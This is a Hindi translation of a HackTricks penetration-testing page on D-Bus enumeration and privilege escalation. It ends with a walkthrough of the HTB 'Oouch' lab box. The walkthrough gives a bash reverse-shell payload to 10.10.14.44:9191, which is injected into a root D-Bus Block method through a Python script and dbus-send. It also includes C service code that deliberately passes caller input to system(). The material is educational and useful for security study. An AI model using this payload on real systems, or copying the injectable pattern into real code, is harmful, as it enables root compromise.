# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus गणना और कमांड इंजेक्शन द्वारा विशेषाधिकार उन्नयन

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**GUI गणना**

Ubuntu डेस्कटॉप परिवेशों में D-Bus का उपयोग अंतर-प्रक्रिया संचार (IPC) के मध्यस्थ के रूप में किया जाता है। Ubuntu में एक साथ कई संदेश बसों का संचालन देखा जाता है: सिस्टम बस, जिसका मुख्य रूप से **विशेषाधिकार प्राप्त सेवाएँ पूरे सिस्टम में प्रासंगिक सेवाएँ उपलब्ध कराने के लिए उपयोग करती हैं**, और हर लॉग-इन उपयोगकर्ता के लिए एक सत्र बस, जो केवल उस विशिष्ट उपयोगकर्ता से संबंधित सेवाएँ उपलब्ध कराती है। यहाँ मुख्य रूप से सिस्टम बस पर ध्यान दिया गया है, क्योंकि यह उच्च विशेषाधिकारों (जैसे root) के साथ चलने वाली सेवाओं से जुड़ी है और हमारा उद्देश्य विशेषाधिकार बढ़ाना है। ध्यान दें कि D-Bus की संरचना में हर सत्र बस के लिए एक 'राउटर' होता है, जो क्लाइंट द्वारा उस सेवा के लिए निर्दिष्ट पते के आधार पर क्लाइंट संदेशों को उपयुक्त सेवाओं तक पहुँचाने के लिए ज़िम्मेदार होता है।<sup>[[1]](#references)</sup>

D-Bus पर सेवाएँ उन **ऑब्जेक्ट** और **इंटरफ़ेस** से परिभाषित होती हैं जिन्हें वे उपलब्ध कराती हैं। ऑब्जेक्ट को सामान्य OOP भाषाओं के क्लास इंस्टेंस जैसा समझा जा सकता है; हर इंस्टेंस की पहचान एक विशिष्ट **ऑब्जेक्ट पथ** से होती है। फ़ाइल सिस्टम पथ के समान यह पथ, सेवा द्वारा उपलब्ध कराए गए प्रत्येक ऑब्जेक्ट की विशिष्ट पहचान करता है। शोध के लिए एक प्रमुख इंटरफ़ेस **org.freedesktop.DBus.Introspectable** है, जिसमें Introspect नाम की एक ही विधि है। यह विधि ऑब्जेक्ट की समर्थित विधियों, सिग्नलों और गुणों का XML निरूपण लौटाती है; यहाँ विधियों पर ध्यान दिया गया है और गुणों तथा सिग्नलों को छोड़ दिया गया है।

D-Bus इंटरफ़ेस के साथ संचार के लिए दो टूल इस्तेमाल किए गए: **gdbus** नाम का CLI टूल, जो स्क्रिप्ट में D-Bus द्वारा उपलब्ध कराई गई विधियों को आसानी से चलाता है, और [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), एक Python-आधारित GUI टूल, जिसे हर बस पर उपलब्ध सेवाओं की गणना करने और प्रत्येक सेवा में मौजूद ऑब्जेक्ट दिखाने के लिए बनाया गया है।

```bash
sudo apt-get install d-feet
```

यदि आप **सत्र बस** की जाँच कर रहे हैं, तो पहले मौजूदा पता सत्यापित करें:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

पहली छवि में D-Bus सिस्टम बस पर पंजीकृत सेवाएँ दिखाई गई हैं। System Bus बटन चुनने के बाद **org.debin.apt** को विशेष रूप से हाइलाइट किया गया है। D-Feet इस सेवा से ऑब्जेक्ट की जानकारी माँगता है और दूसरी छवि में चुने गए ऑब्जेक्ट के इंटरफ़ेस, विधियाँ, गुण तथा सिग्नल दिखाता है। हर विधि के हस्ताक्षर का विवरण भी दिया जाता है।

एक उल्लेखनीय सुविधा सेवा का **प्रोसेस ID (pid)** और **कमांड लाइन** दिखाना है, जो यह पुष्टि करने के लिए उपयोगी है कि सेवा उन्नत विशेषाधिकारों के साथ चल रही है या नहीं—यह शोध की प्रासंगिकता के लिए महत्वपूर्ण है।

**D-Feet विधियों को चलाने की सुविधा भी देता है**: उपयोगकर्ता पैरामीटर के रूप में Python एक्सप्रेशन दर्ज कर सकते हैं, जिन्हें D-Feet सेवा को भेजने से पहले D-Bus प्रकारों में बदल देता है।

हालाँकि, ध्यान दें कि **कुछ विधियों को चलाने से पहले प्रमाणीकरण आवश्यक होता है**। हम इन विधियों को अनदेखा करेंगे, क्योंकि हमारा लक्ष्य बिना क्रेडेंशियल के अपने विशेषाधिकार बढ़ाना है।

यह भी ध्यान दें कि कुछ सेवाएँ किसी उपयोगकर्ता को खास कार्रवाइयाँ करने की अनुमति दी जानी चाहिए या नहीं, यह पूछने के लिए org.freedeskto.PolicyKit1 नाम की दूसरी D-Bus सेवा से संपर्क करती हैं।

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**कमांड लाइन गणना**

### <span class="translation-source-anchor" id="list-service-objects"></span>सेवा ऑब्जेक्ट सूचीबद्ध करें

खुले हुए D-Bus इंटरफ़ेस की सूची इस कमांड से प्राप्त की जा सकती है:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

**`(activatable)`** के रूप में चिह्नित सेवाएँ खास तौर पर दिलचस्प हैं, क्योंकि वे **अभी चल नहीं रही हैं**, लेकिन बस अनुरोध मिलने पर शुरू हो सकती हैं। केवल `busctl list` तक सीमित न रहें; इन नामों को उन वास्तविक बाइनरी से जोड़ें जिन्हें वे चलाएँगी।

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

इससे तुरंत पता चल जाता है कि सक्रिय किए जा सकने वाले नाम के लिए कौन-सा `Exec=` पथ शुरू होगा और किस पहचान के तहत। यदि बाइनरी या उसकी निष्पादन शृंखला का संरक्षण कमजोर है, तो निष्क्रिय सेवा भी विशेषाधिकार-वृद्धि का रास्ता बन सकती है।

विशेषाधिकार-प्राप्त USB-इमेजिंग सेवा के लिए, उसके सिस्टम-बस नाम को इमेज लिखने की कार्रवाई की **प्रभावी** नीति से जोड़ें। विक्रेता का कोई पुराना नियम प्रशासनिक Unix समूह को पासवर्ड माँगे बिना `ResultActive=yes` दे सकता है; पुष्टि करें कि मौजूदा खाते की सदस्यता उस समूह में है, सत्र सक्रिय है, नियम वास्तव में लोड किया गया है और उसे किसी अन्य नियम ने निरस्त नहीं किया है, और स्थापित हेल्पर अब भी कॉल करने वाले द्वारा चुने गए स्रोत और गंतव्य पथ स्वीकार करता है। केवल सेवा विवरण या पैकेज का पुराना संस्करण मनमानी फ़ाइलों तक पहुँच का प्रमाण नहीं है। सक्रियण विवरण का न होना भी पहले से चल रही सेवा की संभावना को खारिज नहीं करता। इमेज लिखने की विधि चलाए बिना स्थिर नीति और सेवा फ़ाइलों की जाँच करें; [मूल सेवा विश्लेषण](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/) देखें।

#### <span class="translation-source-anchor" id="connections"></span>कनेक्शन

[विकिपीडिया से:](https://en.wikipedia.org/wiki/D-Bus) जब कोई प्रक्रिया किसी बस से कनेक्शन स्थापित करती है, तो बस उस कनेक्शन को एक विशेष बस नाम देती है, जिसे _अद्वितीय कनेक्शन नाम_ कहा जाता है। इस प्रकार के बस नाम अपरिवर्तनीय होते हैं—यह सुनिश्चित है कि कनेक्शन मौजूद रहने तक वे नहीं बदलेंगे—और, इससे भी अहम बात यह है कि बस के जीवनकाल में उनका दोबारा उपयोग नहीं किया जा सकता। इसका अर्थ है कि उस बस से जुड़ा कोई अन्य कनेक्शन कभी भी ऐसा अद्वितीय कनेक्शन नाम प्राप्त नहीं करेगा, भले ही वही प्रक्रिया बस से अपना कनेक्शन बंद करके नया कनेक्शन बना ले। अद्वितीय कनेक्शन नाम आसानी से पहचाने जा सकते हैं, क्योंकि वे उस कोलन वर्ण से शुरू होते हैं जिसकी—अन्यथा—अनुमति नहीं है।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>सेवा ऑब्जेक्ट की जानकारी

इसके बाद, आप इंटरफ़ेस के बारे में कुछ जानकारी इस तरह प्राप्त कर सकते हैं:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

बस नाम को उसकी `systemd` यूनिट और निष्पादन योग्य पथ से भी जोड़ें:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

इससे प्रिविलेज एस्केलेशन के दौरान अहम परिचालन प्रश्न का उत्तर मिलता है: **यदि कोई मेथड कॉल सफल होती है, तो कार्रवाई कौन-सी वास्तविक बाइनरी और यूनिट करेगी?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>सेवा ऑब्जेक्ट के इंटरफ़ेस सूचीबद्ध करें

आपके पास पर्याप्त अनुमतियाँ होनी चाहिए।

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>सेवा ऑब्जेक्ट के इंटरफ़ेस का आत्मनिरीक्षण करें

ध्यान दें कि इस उदाहरण में `tree` पैरामीटर का उपयोग करके खोजे गए नवीनतम इंटरफ़ेस को चुना गया था (_पिछला अनुभाग देखें_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

इंटरफ़ेस `htb.oouch.Block` के `.Block` मेथड पर ध्यान दें (यही वह है जिसमें हमारी रुचि है)। अन्य कॉलमों में "s" का अर्थ हो सकता है कि यह एक स्ट्रिंग की अपेक्षा कर रहा है।

कोई जोखिमभरा काम आज़माने से पहले, पहले **पढ़ने पर केंद्रित** या किसी अन्य कम जोखिम वाले मेथड की पुष्टि करें। इससे तीन स्थितियाँ स्पष्ट रूप से अलग हो जाती हैं: गलत सिंटैक्स, पहुँच संभव है लेकिन अनुमति नहीं है, या पहुँच संभव है और अनुमति है।

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>D-Bus मेथड को नीतियों और कार्रवाइयों से जोड़ें

इंट्रोस्पेक्शन आपको बताता है कि आप **क्या** कॉल कर सकते हैं, लेकिन यह नहीं बताता कि किसी कॉल की अनुमति **क्यों** दी जाती है या अस्वीकार की जाती है। वास्तविक प्रिविलेज एस्केलेशन की जाँच के लिए आमतौर पर आपको **तीनों परतों को एक साथ** देखना होगा:

1. **एक्टिवेशन मेटाडेटा** (`.service` फ़ाइलें या `SystemdService=`) से पता करें कि वास्तव में कौन-सा बाइनरी और यूनिट चलेगा।
2. **D-Bus XML नीति** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) से पता करें कि किसे `own`, `send_destination`, या `receive_sender` करने की अनुमति है।
3. **Polkit एक्शन फ़ाइलें** (`/usr/share/polkit-1/actions/*.policy`) से डिफ़ॉल्ट प्राधिकरण मॉडल (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`) जानें।

उपयोगी कमांड:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

D-Bus मेथड और Polkit एक्शन के बीच **1:1 मैपिंग** न मानें। संशोधित किए जा रहे ऑब्जेक्ट या रनटाइम संदर्भ के आधार पर एक ही मेथड अलग एक्शन चुन सकता है। इसलिए व्यावहारिक कार्यप्रवाह यह है:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` चलाएँ और प्रासंगिक `.policy` फ़ाइलों में grep करें
3. `busctl call`, `gdbus call`, या `dbusmap --enable-probes --null-agent` से कम जोखिम वाली लाइव जाँच करें

प्रॉक्सी या संगतता सेवाओं पर विशेष ध्यान देना चाहिए। कोई **root के रूप में चलने वाली प्रॉक्सी** , जो अपने पहले से स्थापित कनेक्शन के ज़रिए अनुरोधों को किसी दूसरी D-Bus सेवा तक अग्रेषित करती है, अनजाने में बैकएंड को हर अनुरोध को UID 0 से आया हुआ मानने पर मजबूर कर सकती है, जब तक कि मूल कॉलर की पहचान की फिर से पुष्टि न की जाए।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>मॉनिटर/कैप्चर इंटरफ़ेस

पर्याप्त विशेषाधिकारों के साथ (केवल `send_destination` और `receive_sender` विशेषाधिकार पर्याप्त नहीं हैं) आप **D-Bus संचार की निगरानी** कर सकते हैं।

किसी **संचार** की **निगरानी** करने के लिए आपको **रूट होना** होगा। यदि रूट होने पर भी समस्या आ रही है, तो देखें [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) और [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> यदि आप जानते हैं कि D-Bus कॉन्फ़िगरेशन फ़ाइल को इस तरह कैसे सेट करें कि **गैर-रूट उपयोगकर्ता संचार को सूँघ सकें** , तो कृपया **मुझसे संपर्क करें**!

निगरानी के विभिन्न तरीके:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

निम्नलिखित उदाहरण में `htb.oouch.Block` इंटरफ़ेस की निगरानी की जाती है और **संदेश "**_**lalalalal**_**" गलत संचार के माध्यम से भेजा जाता है**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

नतीजों को ऐसी **pcapng** फ़ाइल में सहेजने के लिए, जिसे Wireshark खोल सकता है, `capture` की जगह `monitor` का उपयोग करें:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>सारा शोर फ़िल्टर करना <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

यदि बस पर बहुत ज़्यादा जानकारी हो, तो इस तरह का मैच नियम दें:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

एक से अधिक नियम दिए जा सकते हैं। यदि कोई संदेश _किसी भी_ नियम से मेल खाता है, तो वह संदेश प्रिंट किया जाएगा। उदाहरण के लिए:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

मैच नियमों के सिंटैक्स की अधिक जानकारी के लिए [D-Bus दस्तावेज़](http://dbus.freedesktop.org/doc/dbus-specification.html) देखें।<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>और जानकारी

`busctl` में और भी विकल्प हैं, [**वे सब यहाँ देखें**](https://www.freedesktop.org/software/systemd/man/busctl.html)।

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**कमज़ोर परिदृश्य**

HTB के होस्ट "oouch" के अंदर उपयोगकर्ता **qtc** के रूप में आपको _/etc/dbus-1/system.d/htb.oouch.Block.conf_ में स्थित एक **अप्रत्याशित D-Bus कॉन्फ़िगरेशन फ़ाइल** मिल सकती है:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

पिछले कॉन्फ़िगरेशन से ध्यान दें कि इस D-BUS संचार के ज़रिए जानकारी भेजने और प्राप्त करने के लिए **आपको उपयोगकर्ता `root` या `www-data` होना होगा**।

Docker कंटेनर **aeb4525789d8** के अंदर उपयोगकर्ता **qtc** के रूप में आपको फ़ाइल _/code/oouch/routes.py._ में dbus से संबंधित कुछ कोड मिल सकते हैं। यह दिलचस्प कोड है:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

जैसा कि आप देख सकते हैं, यह **D-Bus इंटरफ़ेस से जुड़ता है** और **"Block" फ़ंक्शन** को "client_ip" भेजता है।

D-Bus कनेक्शन के दूसरी ओर एक C में संकलित बाइनरी चल रही है। यह कोड D-Bus कनेक्शन पर **IP पते सुनता है** और दिए गए IP पते को ब्लॉक करने के लिए **`system` फ़ंक्शन के ज़रिए iptables को कॉल करता है**।\
**`system` को कॉल जान-बूझकर कमांड इंजेक्शन के प्रति असुरक्षित है**, इसलिए नीचे दिए गए जैसा पेलोड रिवर्स शेल बनाएगा: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>इसका एक्सप्लॉइट करें

इस पेज के अंत में आपको **D-Bus एप्लिकेशन का पूरा C कोड** मिल सकता है। इसके अंदर, पंक्तियों 91-97 में आप देख सकते हैं कि **`D-Bus object path`** **और `interface name`** कैसे **पंजीकृत** किए जाते हैं। D-Bus कनेक्शन को जानकारी भेजने के लिए यह जानकारी ज़रूरी होगी:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

साथ ही, पंक्ति 57 में आप देख सकते हैं कि इस D-Bus संचार के लिए पंजीकृत **एकमात्र मेथड** का नाम `Block`(_**इसीलिए अगले अनुभाग में पेलोड सेवा ऑब्जेक्ट `htb.oouch.Block`, इंटरफ़ेस `/htb/oouch/Block` और मेथड नाम `Block` को भेजे जाएंगे**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

नीचे दिया गया Python कोड `Block` मेथड को `block_iface.Block(runme)` के ज़रिए D-Bus कनेक्शन पर पेलोड भेजेगा (_ध्यान दें कि इसे पिछले कोड खंड से निकाला गया है_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl और dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` “Message Bus” को संदेश भेजने के लिए इस्तेमाल किया जाने वाला टूल है।
- Message Bus – एक ऐसा सॉफ़्टवेयर जिसका उपयोग सिस्टम ऐप्लिकेशनों के बीच आसानी से संचार कराने के लिए करते हैं। यह Message Queue (संदेश क्रम में व्यवस्थित होते हैं) से संबंधित है, लेकिन Message Bus में संदेश सब्सक्रिप्शन मॉडल के तहत भेजे जाते हैं और यह बहुत तेज़ भी होता है।
- “-system” टैग यह बताने के लिए इस्तेमाल होता है कि यह सिस्टम संदेश है, सेशन संदेश नहीं (डिफ़ॉल्ट रूप से)।
- “–print-reply” टैग हमारे संदेश को सही ढंग से प्रिंट करने और किसी भी जवाब को मनुष्यों के पढ़ने योग्य फ़ॉर्मैट में प्राप्त करने के लिए इस्तेमाल होता है।
- “–dest=Dbus-Interface-Block” Dbus इंटरफ़ेस का पता है।
- “–string:” – इंटरफ़ेस को भेजे जाने वाले संदेश का प्रकार। संदेश भेजने के कई फ़ॉर्मैट हैं, जैसे double, bytes, booleans, int, objpath। इसमें से, “ऑब्जेक्ट पाथ” तब उपयोगी होता है जब हम D-Bus इंटरफ़ेस को किसी फ़ाइल का पाथ भेजना चाहते हैं। इस मामले में, फ़ाइल के नाम के रूप में इंटरफ़ेस को कमांड भेजने के लिए हम एक विशेष फ़ाइल (FIFO) का उपयोग कर सकते हैं। “string:;” – इसका उपयोग ऑब्जेक्ट पाथ को फिर से कॉल करने के लिए किया जाता है, जहाँ हम FIFO रिवर्स शेल फ़ाइल/कमांड रखते हैं।

_ध्यान दें कि `htb.oouch.Block.Block` में, पहला भाग (`htb.oouch.Block`) सर्विस ऑब्जेक्ट को संदर्भित करता है और अंतिम भाग (`.Block`) मेथड के नाम को संदर्भित करता है।_

### <span class="translation-source-anchor" id="c-code"></span>C कोड

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>स्वचालित एन्यूमरेशन सहायक (2023-2025)

